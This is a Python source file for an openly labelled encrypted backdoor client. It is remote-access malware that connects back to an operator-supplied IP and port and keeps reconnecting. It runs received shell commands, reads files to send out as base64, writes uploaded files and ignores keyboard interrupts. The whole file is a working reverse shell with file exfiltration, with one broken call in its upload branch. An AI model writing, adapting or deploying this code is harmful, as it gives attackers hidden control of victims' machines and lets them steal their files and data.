import socket
import time
import json
import argparse
import os
import subprocess
import os
import base64
import hashlib
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad, unpad

class BackdoorClient:
    def __init__(self, ip, port, password):
        self.ip = ip
        self.port = port
        self.socket = None
        self.cwd = os.getcwd()
        self.key = hashlib.sha256(password.encode()).digest()

    def encrypt(self, data):
        rand_bytes = get_random_bytes(16)
        cipher = AES.new(self.key, AES.MODE_CBC, rand_bytes)
        encrypted = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
        return base64.b64encode(rand_bytes + encrypted).decode('utf-8')

    def decrypt(self,data):
        raw = base64.b64decode(data)
        rand_bytes = raw[:16]
        encrypted = raw[16:]
        cipher = AES.new(self.key, AES.MODE_CBC, rand_bytes)
        decrypted = unpad(cipher.decrypt(encrypted), AES.block_size)
        return decrypted.decode('utf-8')

    def connect(self):
        while True:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.ip, self.port))
                print(f"Connected to {self.ip}:{self.port}")
                return True
            except ConnectionRefusedError:
                print("Connection failed, retrying in 5 seconds...")
                time.sleep(5)
            except Exception as e:
                print("Error:", e, "retrying...")
                time.sleep(5)

    def send_encrypted(self, data):
        try:
            json_data = json.dumps(data)
            encrypted = self.encrypt(json_data)
            self.socket.send(encrypted.encode('utf-8') + b'\n')
        except Exception as e:
            print(f"Send error: {e}")
            return False
        return True

    def recv_encrypted(self):
        try:
            buffer = b''
            while b'\n' not in buffer:
                chunk = self.socket.recv(4096)
                if not chunk:
                    return None
                buffer += chunk

            encrypted_data = buffer.split(b'\n')[0].decode('utf-8')
            decrypted = self.decrypt(encrypted_data)
            return json.loads(decrypted)
        except Exception as e:
            print(f"Receive error: {e}")
            return None

    def execute_command(self, command):
        try:
            process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE, cwd=self.cwd)
            output = process.stdout.read() + process.stderr.read()
            return output.decode('utf-8', errors='ignore')
        except Exception as e:
            return f"Error executing command: {str(e)}"
        
    def change_directory(self, path):
        try:
            os.chdir(path)
            self.cwd = os.getcwd()
            return f"Changed directory to: {self.cwd}"
        except Exception as e:
            return f"Error changing directory: {str(e)}"

    def read_file(self, filepath):
        try:
            with open(filepath, 'rb') as f:
                file_data = f.read()
            return base64.b64encode(file_data).decode('utf-8')
        except Exception as e:
            return f"Error reading file: {str(e)}"

    def write_file(self, filepath, content_b64):
        try:
            file_data = base64.b64decode(content_b64)
            with open(filepath, 'wb') as f:
                f.write(file_data)
            return f"File written successfully: {filepath}"
        except Exception as e:
            return f"Error writing file: {str(e)}"

    def handle_command(self, command_data):
        cmd_type = command_data.get('command')
        data = command_data.get('data')

        if cmd_type == 'execute':
            result = self.execute_command(data)
            return {'status': 'success', 'result': result}
        elif cmd_type == 'cd':
            result = self.change_directory(data)
            return {'status': 'success', 'result': result}
        elif cmd_type == 'download':
            result = self.read_file(data)
            if result.startswith('Error'):
                return {'status': 'error', 'result': result}
            return {'status': 'success', 'result': result}

        elif cmd_type == 'upload':
            filepath = data.get('filepath')
            content = data.get('content')
            result = self.write_path(filepath, content)
            return {'status': 'success', 'result': result}

        elif cmd_type == 'exit':
            return {'status': 'exit', 'result': 'Terminating connection'}

        else:
            return {'status': 'error', 'result': 'Unknown command'}

    def run(self):
        while True:
            try:
                if not self.connect():
                    continue

                try:
                    while True:
                        command_data = self.recv_encrypted()
                        if not command_data:
                            print("Connection lost")
                            break

                        response = self.handle_command(command_data)

                        if response['status'] == 'exit':
                            print("Exit command received")
                            self.socket.close()
                            return

                        if not self.send_encrypted(response):
                            break

                except Exception as e:
                    print("Error in main loop:", e)

                finally:
                    if self.socket:
                        self.socket.close()
                    print("Reconnecting...")
                    time.sleep(5)
            except KeyboardInterrupt:
                print("Interrupted! Continuing...")
                continue

def main():
    parser = argparse.ArgumentParser(description="Encrypted Backdoor Client")
    parser.add_argument('--ip', required=True, help="Server IP to connect")
    parser.add_argument('--port', required=True, type=int, help="Port to connect to")
    parser.add_argument('--password', help="Encryption password")
    args = parser.parse_args()

    client = BackdoorClient(args.ip, args.port, args.password)
    client.run()

if __name__ == "__main__":
    main()
